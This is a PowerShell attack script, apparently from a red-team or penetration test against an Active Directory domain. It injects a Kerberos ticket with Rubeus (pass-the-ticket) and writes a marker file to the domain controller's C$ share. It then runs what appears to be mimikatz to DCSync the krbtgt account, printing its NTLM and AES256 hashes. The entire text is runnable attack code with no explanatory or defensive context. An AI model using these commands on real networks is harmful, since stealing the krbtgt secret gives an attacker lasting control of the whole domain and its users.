$ErrorActionPreference='Continue'
"=== PURGE"; klist purge 2>&1 | Out-String
"=== PTT"
$p = & C:\Temp\Rubeus.exe ptt /ticket:C:\Temp\ad4.kirbi 2>&1 | Out-String
$p.Substring([Math]::Max(0,$p.Length-350))
"=== KLIST"
klist 2>&1 | Select-String -Pattern 'Client:|Server:' | % { $_.Line }
"=== MARKER"
Remove-Item \\dc01\C$\Windows\Temp\artex_esc1_marker3.txt -ErrorAction SilentlyContinue
"ARTEX-ESC1-PKINIT-TGT " + (Get-Date -Format o) | Out-File -Encoding ascii \\dc01\C$\Windows\Temp\artex_esc1_marker3.txt
"rc=$LASTEXITCODE"; Get-Content \\dc01\C$\Windows\Temp\artex_esc1_marker3.txt
"=== DCSYNC"
& C:\Temp\mk.exe "privilege::debug" "lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:krbtgt /authticket:C:\Temp\ad4.kirbi" "exit" 2>&1 | Select-String -Pattern 'SAM Username|NTLM:|Object RID|aes256_hmac       \(4096\)' | % { $_.Line }